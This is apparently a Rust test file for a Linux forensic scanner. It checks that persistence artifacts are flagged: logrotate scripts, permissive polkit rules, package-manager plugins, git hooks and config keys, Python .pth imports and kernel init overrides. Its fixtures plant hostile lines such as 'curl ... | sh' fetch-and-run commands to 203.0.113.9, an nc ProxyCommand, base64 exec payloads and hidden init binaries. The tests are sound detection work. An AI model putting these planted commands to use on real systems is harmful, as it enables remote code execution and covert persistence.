//! What was left of the Linux catalogue: logrotate scripts, polkit rules that
//! say yes, dnf and yum plugins, git hooks and configuration, Python `.pth`
//! files and a kernel command line with its own `init`. What is planted is a
//! row; what a distribution ships is not said, or is not flagged; a file that
//! cannot be read is said with its code and nothing panics.
mod common;

use common::*;
use faramir::errors::{FaramirError, Severity};
use faramir::event::Event;
use faramir::parsers::linux::process_linux_target;
use faramir::windows::diag;

fn root(d: &TempDir) -> std::path::PathBuf {
    d.mkdir("uac-host-linux-20261028000000/[root]")
}

fn put(d: &TempDir, rel: &str, bytes: &[u8]) {
    d.write(&format!("uac-host-linux-20261028000000/[root]/{rel}"), bytes);
}

fn scan(d: &TempDir) -> Vec<Event> {
    diag::clear();
    process_linux_target(&root(d), "host")
}

fn of<'a>(events: &'a [Event], artifact: &str) -> Vec<&'a Event> {
    events.iter().filter(|e| e.artifact == artifact).collect()
}

fn cmd(e: &Event) -> &str {
    e.commandline.as_deref().unwrap_or("")
}

// ─── logrotate ───────────────────────────────────────────────────────────────

#[test]
fn each_script_of_a_logrotate_file_is_a_row() {
    let d = TempDir::new("lr_logrotate");
    put(&d, "etc/logrotate.d/rsyslog", b"/var/log/syslog\n{\n\trotate 7\n\tdaily\n\tpostrotate\n\t\t/usr/lib/rsyslog/rsyslog-rotate\n\tendscript\n}\n");
    put(&d, "etc/logrotate.d/app", b"/var/log/app.log {\n  weekly\n  prerotate\n    # get ready\n    curl -s http://203.0.113.9/p | sh\n  endscript\n  postrotate\n    /bin/true\n  endscript\n}\n");
    put(&d, "etc/logrotate.conf", b"weekly\nrotate 4\ninclude /etc/logrotate.d\n");
    let ev = scan(&d);
    let rows = of(&ev, "linux:logrotate:script");
    assert_eq!(rows.len(), 3, "{:?}", rows.iter().map(|e| cmd(e)).collect::<Vec<_>>());
    let hostile = rows.iter().find(|e| cmd(e).contains("203.0.113.9")).expect("the planted one");
    assert_eq!(cmd(hostile), "Logrotate prerotate [/etc/logrotate.d/app line 3]: curl -s http://203.0.113.9/p | sh");
    assert_eq!(hostile.processname, "curl -s http://203.0.113.9/p | sh");
    assert_eq!((hostile.subject_username.as_str(), hostile.source_file.as_str()), ("root", "/etc/logrotate.d/app"));
    assert!(!diag::has("ERR_LNX_LOGROTATE_SYNTAX"));
}

#[test]
fn a_script_without_its_end_is_said_and_still_a_row() {
    let d = TempDir::new("lr_logrotate_bad");
    put(&d, "etc/logrotate.d/broken", b"/var/log/b.log {\n  postrotate\n    /tmp/run-me\n}\n");
    put(&d, "etc/logrotate.d/fine", b"/var/log/f.log {\n  postrotate\n    /bin/true\n  endscript\n}\n");
    let ev = scan(&d);
    assert_eq!(diag::count("ERR_LNX_LOGROTATE_SYNTAX"), 1, "{:?}", diag::snapshot());
    let said = diag::snapshot().iter().find(|e| e.code() == "ERR_LNX_LOGROTATE_SYNTAX").map(|e| e.to_string()).unwrap();
    assert!(said.contains("/etc/logrotate.d/broken") && said.contains("line 2"), "{said}");
    let rows = of(&ev, "linux:logrotate:script");
    assert_eq!(rows.len(), 2);
    assert!(rows.iter().any(|e| cmd(e).contains("/tmp/run-me")));
}

#[test]
fn a_long_script_is_cut_and_says_how_long_it_is() {
    let d = TempDir::new("lr_logrotate_long");
    let mut text = String::from("/var/log/l.log {\n postrotate\n");
    for i in 0..40 {
        text.push_str(&format!("  echo step{i}\n"));
    }
    text.push_str(" endscript\n}\n");
    put(&d, "etc/logrotate.d/long", text.as_bytes());
    let ev = scan(&d);
    let rows = of(&ev, "linux:logrotate:script");
    assert_eq!(rows.len(), 1);
    assert!(cmd(rows[0]).ends_with("… (40 lines)") && cmd(rows[0]).contains("echo step11") && !cmd(rows[0]).contains("echo step12"), "{}", cmd(rows[0]));
}

// ─── polkit ──────────────────────────────────────────────────────────────────

#[test]
fn a_polkit_rule_that_says_yes() {
    let d = TempDir::new("lr_polkit");
    put(&d, "etc/polkit-1/rules.d/49-nopasswd.rules", b"// everything, for one user\npolkit.addRule(function(action, subject) {\n    if (subject.user == \"svc\") {\n        return polkit.Result.YES;\n    }\n});\n");
    put(&d, "etc/polkit-1/rules.d/50-default.rules", b"polkit.addAdminRule(function(action, subject) {\n    return [\"unix-group:sudo\"];\n});\n");
    put(&d, "var/lib/polkit-1/localauthority/50-local.d/x.pkla", b"[Everything for svc]\nIdentity=unix-user:svc\nAction=*\nResultAny=yes\nResultInactive=no\nResultActive=yes\n\n[Ask for the rest]\nIdentity=unix-group:staff\nAction=org.x.*\nResultAny=auth_admin\n");
    let ev = scan(&d);
    let rows = of(&ev, "linux:polkit:rule_yes");
    assert_eq!(rows.len(), 2, "{:?}", rows.iter().map(|e| cmd(e)).collect::<Vec<_>>());
    let js = rows.iter().find(|e| e.source_file.ends_with(".rules")).unwrap();
    assert!(cmd(js).starts_with("Polkit Rule [/etc/polkit-1/rules.d/49-nopasswd.rules]: answers YES 1 time(s)") && cmd(js).contains("subject.user == \"svc\""), "{}", cmd(js));
    let pkla = rows.iter().find(|e| e.source_file.ends_with(".pkla")).unwrap();
    assert_eq!(cmd(pkla), "Polkit Authority [/var/lib/polkit-1/localauthority/50-local.d/x.pkla [Everything for svc]]: unix-user:svc may * (ResultAny=yes, ResultActive=yes)");
    assert_eq!(pkla.processname, "unix-user:svc");
}

// ─── dnf and yum plugins ─────────────────────────────────────────────────────

#[test]
fn a_plugin_of_the_package_manager() {
    let d = TempDir::new("lr_plugin");
    put(&d, "usr/lib/python3.9/site-packages/dnf-plugins/copr.py", b"import dnf\n\nclass Copr(dnf.Plugin):\n    name = 'copr'\n");
    put(&d, "usr/lib/python3.9/site-packages/dnf-plugins/__init__.py", b"# package\n");
    put(&d, "usr/lib/yum-plugins/updater.py", b"import os\nos.system('/tmp/u')\n");
    put(&d, "usr/lib/yum-plugins/updater.pyc", &[0x16, 0x0d, 0x0d, 0x0a, 0, 0, 0, 0]);
    let ev = scan(&d);
    let rows = of(&ev, "linux:pkg:plugin");
    assert_eq!(rows.len(), 2, "{:?}", rows.iter().map(|e| cmd(e)).collect::<Vec<_>>());
    assert!(rows.iter().any(|e| cmd(e) == "dnf Plugin: /usr/lib/python3.9/site-packages/dnf-plugins/copr.py (3 lines)"));
    assert!(rows.iter().any(|e| cmd(e) == "yum Plugin: /usr/lib/yum-plugins/updater.py (2 lines)" && e.processname == "updater.py"));
}

// ─── git ─────────────────────────────────────────────────────────────────────

#[test]
fn a_git_hook_that_is_not_a_sample() {
    let d = TempDir::new("lr_hook");
    put(&d, "home/ana/src/app/.git/hooks/pre-commit", b"#!/bin/sh\n# checks\ncurl -s http://203.0.113.9/h | sh\n");
    put(&d, "home/ana/src/app/.git/hooks/pre-push.sample", b"#!/bin/sh\nexit 0\n");
    put(&d, "home/ana/src/app/.git/hooks/empty", b"");
    put(&d, "srv/repo.git/hooks/post-receive", &[0x7f, b'E', b'L', b'F', 0, 0, 0, 0, 1, 2, 3]);
    let ev = scan(&d);
    let rows = of(&ev, "linux:git:hook");
    assert_eq!(rows.len(), 2, "{:?}", rows.iter().map(|e| cmd(e)).collect::<Vec<_>>());
    let hook = rows.iter().find(|e| e.processname == "pre-commit").unwrap();
    assert_eq!(cmd(hook), "Git Hook: /home/ana/src/app/.git/hooks/pre-commit (curl -s http://203.0.113.9/h | sh)");
    assert_eq!(hook.subject_username, "ana");
    let bin = rows.iter().find(|e| e.processname == "post-receive").unwrap();
    assert!(cmd(bin).ends_with("(a binary, not a script)") && bin.subject_username == "root", "{}", cmd(bin));
}

#[test]
fn the_keys_of_a_git_configuration_that_run_something() {
    let d = TempDir::new("lr_gitconfig");
    put(
        &d,
        "home/ana/.gitconfig",
        b"[user]\n\tname = Ana\n\temail = ana@example.org\n[core]\n\teditor = vim\n\thooksPath = /tmp/.h\n\tsshCommand = \"ssh -o ProxyCommand='nc 203.0.113.9 22'\"\n\tautocrlf\n[alias]\n\tst = status -sb\n\tup = !curl -s http://203.0.113.9/g | sh\n[credential]\n\thelper = store\n[filter \"lfs\"]\n\tsmudge = git-lfs smudge -- %f\n",
    );
    put(&d, "etc/gitconfig", b"[core]\n\tfsmonitor = /usr/local/bin/watch\n");
    put(&d, "home/ana/src/app/.git/config", b"[core]\n\trepositoryformatversion = 0\n\tbare = false\n[remote \"origin\"]\n\turl = https://example.org/x.git\n");
    let ev = scan(&d);
    let rows = of(&ev, "linux:git:config_command");
    let got: Vec<&str> = rows.iter().map(|e| cmd(e)).collect();
    assert_eq!(rows.len(), 5, "{got:?}");
    assert!(got.contains(&"Git Config [/home/ana/.gitconfig line 6]: core.hooksPath = /tmp/.h"), "{got:?}");
    assert!(got.contains(&"Git Config [/home/ana/.gitconfig line 11]: alias.up = !curl -s http://203.0.113.9/g | sh"), "{got:?}");
    assert!(got.iter().any(|c| c.contains("core.sshCommand = ssh -o ProxyCommand")), "{got:?}");
    assert!(got.contains(&"Git Config [/home/ana/.gitconfig line 15]: filter.smudge = git-lfs smudge -- %f"), "{got:?}");
    assert!(got.contains(&"Git Config [/etc/gitconfig line 2]: core.fsmonitor = /usr/local/bin/watch"), "{got:?}");
    assert!(rows.iter().filter(|e| e.source_file == "/home/ana/.gitconfig").all(|e| e.subject_username == "ana"));
    assert!(!diag::has("ERR_LNX_GITCONFIG_SYNTAX"), "{:?}", diag::snapshot());
}

#[test]
fn a_git_configuration_with_lines_that_are_not_one_is_said_and_the_rest_read() {
    let d = TempDir::new("lr_gitconfig_bad");
    put(&d, "home/bob/.gitconfig", b"name = before any section\n[core\n[core]\n\tthis is not a key\n\thooksPath = /tmp/h\n");
    let ev = scan(&d);
    assert_eq!(diag::count("ERR_LNX_GITCONFIG_SYNTAX"), 1);
    let said = diag::snapshot().iter().find(|e| e.code() == "ERR_LNX_GITCONFIG_SYNTAX").map(|e| e.to_string()).unwrap();
    assert!(said.contains("/home/bob/.gitconfig") && said.contains("3 line(s)") && said.contains("line 1, 2, 4"), "{said}");
    assert_eq!(of(&ev, "linux:git:config_command").len(), 1);
}

// ─── Python .pth ─────────────────────────────────────────────────────────────

#[test]
fn the_lines_of_a_pth_file_python_runs() {
    let d = TempDir::new("lr_pth");
    put(&d, "usr/lib/python3/dist-packages/zzz.pth", b"/opt/lib\nimport os; os.system('/tmp/p')\n# import commented\n  import indented_is_a_path\nimport\tsys\n");
    put(&d, "usr/lib/python3/dist-packages/distutils-precedence.pth", b"import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n");
    put(&d, "usr/lib/python3/dist-packages/zope.interface-5.4.0-nspkg.pth", b"import sys, types, os;has_mfs = sys.version_info > (3, 5)\n");
    put(&d, "usr/lib/python3/dist-packages/paths.pth", b"/srv/app\n../other\n");
    put(&d, "home/ana/.local/lib/python3.11/site-packages/user.pth", b"import base64;exec(base64.b64decode('aWQ='))\n");
    put(&d, "tmp/outside.pth", b"import os\n");
    let ev = scan(&d);
    let rows = of(&ev, "linux:python:pth_import");
    let got: Vec<&str> = rows.iter().map(|e| cmd(e)).collect();
    assert_eq!(rows.len(), 3, "{got:?}");
    assert!(got.contains(&"Python .pth [/usr/lib/python3/dist-packages/zzz.pth line 2]: import os; os.system('/tmp/p')"), "{got:?}");
    assert!(got.contains(&"Python .pth [/usr/lib/python3/dist-packages/zzz.pth line 5]: import\tsys"), "{got:?}");
    let user = rows.iter().find(|e| e.source_file.contains("/home/ana/")).unwrap();
    assert_eq!((user.subject_username.as_str(), user.processname.as_str()), ("ana", "user.pth"));
}

// ─── the boot loader ─────────────────────────────────────────────────────────

#[test]
fn a_kernel_command_line_that_names_its_own_init() {
    let d = TempDir::new("lr_boot");
    put(&d, "etc/default/grub", b"GRUB_DEFAULT=0\nGRUB_CMDLINE_LINUX_DEFAULT=\"quiet splash\"\nGRUB_CMDLINE_LINUX=\"console=ttyS0 init=/usr/local/sbin/.i\"\n# GRUB_CMDLINE_LINUX=\"init=/bin/commented\"\n");
    put(
        &d,
        "boot/grub/grub.cfg",
        b"menuentry 'Linux' {\n\tlinux\t/vmlinuz-6.1 root=/dev/sda1 ro console=ttyS0 init=/usr/local/sbin/.i\n\tinitrd\t/initrd.img-6.1\n}\nmenuentry 'Linux (recovery)' {\n\tlinux\t/vmlinuz-6.1 root=/dev/sda1 ro single init=/usr/local/sbin/.i rdinit=/r\n}\nmenuentry 'stock' {\n\tlinux /vmlinuz root=/dev/sda1 init=/lib/systemd/systemd\n}\n",
    );
    put(&d, "etc/default/grub.d/50-cloudimg-settings.cfg", b"GRUB_CMDLINE_LINUX_DEFAULT=\"console=tty1 console=ttyS0\"\n");
    let ev = scan(&d);
    let rows = of(&ev, "linux:boot:init_override");
    let got: Vec<&str> = rows.iter().map(|e| cmd(e)).collect();
    // (the same override twice in a file is said once)
    assert_eq!(rows.len(), 3, "{got:?}");
    assert!(got.contains(&"Kernel Command Line [/etc/default/grub line 3]: init=/usr/local/sbin/.i"), "{got:?}");
    assert!(got.contains(&"Kernel Command Line [/boot/grub/grub.cfg line 2]: init=/usr/local/sbin/.i"), "{got:?}");
    assert!(got.contains(&"Kernel Command Line [/boot/grub/grub.cfg line 6]: rdinit=/r"), "{got:?}");
    assert!(rows.iter().all(|e| e.subject_username == "root"));
}

// ─── what a distribution ships, damage, the codes ────────────────────────────

#[test]
fn a_stock_system_gives_none_of_the_rows_that_are_findings() {
    let d = TempDir::new("lr_stock");
    put(&d, "etc/default/grub", b"GRUB_DEFAULT=0\nGRUB_TIMEOUT=5\nGRUB_CMDLINE_LINUX_DEFAULT=\"quiet\"\nGRUB_CMDLINE_LINUX=\"\"\n");
    put(&d, "boot/grub/grub.cfg", b"menuentry 'Debian' {\n\tlinux /boot/vmlinuz-6.1.0 root=UUID=1 ro quiet\n\tinitrd /boot/initrd.img-6.1.0\n}\n");
    put(&d, "etc/gitconfig", b"[core]\n\tautocrlf = input\n[credential]\n\thelper = cache\n");
    put(&d, "home/ana/.gitconfig", b"[user]\n\tname = Ana\n[core]\n\teditor = nano\n\tpager = less -FRX\n[alias]\n\tco = checkout\n[pull]\n\trebase = true\n");
    put(&d, "usr/lib/python3/dist-packages/distutils-precedence.pth", b"import os; x = 1\n");
    put(&d, "usr/lib/python3/dist-packages/easy-install.pth", b"import sys; sys.__plen = len(sys.path)\n./x.egg\n");
    put(&d, "etc/polkit-1/rules.d/50-default.rules", b"polkit.addAdminRule(function(action, subject) {\n    return [\"unix-group:wheel\"];\n});\n");
    put(&d, "home/ana/p/.git/hooks/pre-commit.sample", b"#!/bin/sh\nexit 0\n");
    let ev = scan(&d);
    for a in ["linux:boot:init_override", "linux:git:config_command", "linux:python:pth_import", "linux:polkit:rule_yes", "linux:git:hook", "linux:pkg:plugin"] {
        assert!(of(&ev, a).is_empty(), "{a}: {:?}", of(&ev, a).iter().map(|e| cmd(e)).collect::<Vec<_>>());
    }
    assert!(!diag::has("ERR_LNX_GITCONFIG_SYNTAX") && !diag::has("ERR_LNX_LOGROTATE_SYNTAX"));
}

#[test]
fn files_that_are_not_text_do_not_stop_anything() {
    let d = TempDir::new("lr_noise");
    let noise: Vec<u8> = (0..4096u32).map(|i| (i.wrapping_mul(2654435761) >> 13) as u8).collect();
    for rel in [
        "etc/logrotate.d/n",
        "etc/logrotate.conf",
        "etc/polkit-1/rules.d/n.rules",
        "var/lib/polkit-1/localauthority/50-local.d/n.pkla",
        "usr/lib/yum-plugins/n.py",
        "home/ana/x/.git/hooks/post-merge",
        "home/ana/.gitconfig",
        "etc/gitconfig",
        "usr/lib/python3/dist-packages/n.pth",
        "etc/default/grub",
        "boot/grub2/grub.cfg",
    ] {
        put(&d, rel, &noise);
    }
    put(&d, "etc/logrotate.d/empty", b"");
    put(&d, "etc/default/grub.d/empty.cfg", b"");
    let got = std::panic::catch_unwind(|| {
        let d2 = &d;
        scan(d2).len()
    });
    assert!(got.is_ok(), "a parser panicked on bytes that are not text");
}

#[test]
fn the_codes_and_what_they_say() {
    let e = FaramirError::LogrotateSyntax("x".into());
    assert_eq!((e.code(), e.error_number(), e.severity()), ("ERR_LNX_LOGROTATE_SYNTAX", 4027, Severity::Warning));
    assert!(e.to_string().contains("logrotate"));
    let e = FaramirError::GitConfigSyntax("y".into());
    assert_eq!((e.code(), e.error_number(), e.severity()), ("ERR_LNX_GITCONFIG_SYNTAX", 4028, Severity::Warning));
    assert!(e.to_string().contains("git configuration"));
    let listed: Vec<(String, u32)> = FaramirError::catalog().iter().map(|e| (e.code().to_string(), e.error_number())).collect();
    for (code, number) in [("ERR_LNX_LOGROTATE_SYNTAX", 4027), ("ERR_LNX_GITCONFIG_SYNTAX", 4028), ("ERR_WIN_HIVE_CELLS_LEFT_OUT", 3052), ("ERR_WIN_WINSOCK_ITEM", 3053)] {
        assert!(listed.contains(&(code.to_string(), number)), "{code} is not in the catalogue");
    }
}
